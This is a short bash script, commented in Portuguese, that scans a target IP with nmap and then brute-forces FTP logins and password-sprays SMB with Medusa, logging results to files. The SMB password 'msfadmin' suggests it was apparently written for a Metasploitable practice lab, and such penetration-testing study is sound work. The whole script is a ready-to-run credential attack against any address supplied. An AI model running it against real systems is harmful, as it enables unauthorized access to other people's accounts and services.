#!/usr/bin/env bash
set -euo pipefail

if [ "$#" -lt 1 ]; then
  echo "Uso: $0 <IP_ALVO>"
  exit 1
fi

TARGET="$1"
mkdir -p logs

echo "[*] Scan Nmap..."
nmap -sV -p 21,80,139,445 "$TARGET" | tee "logs/nmap_${TARGET}.txt"

echo "[*] Medusa FTP..."
medusa -h "$TARGET" -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 \
  | tee "logs/medusa_ftp_${TARGET}.txt"

echo "[*] Medusa SMB (password spraying)..."
medusa -h "$TARGET" -U wordlists/users.txt -p msfadmin -M smbnt -t 2 \
  | tee "logs/medusa_smb_${TARGET}.txt"
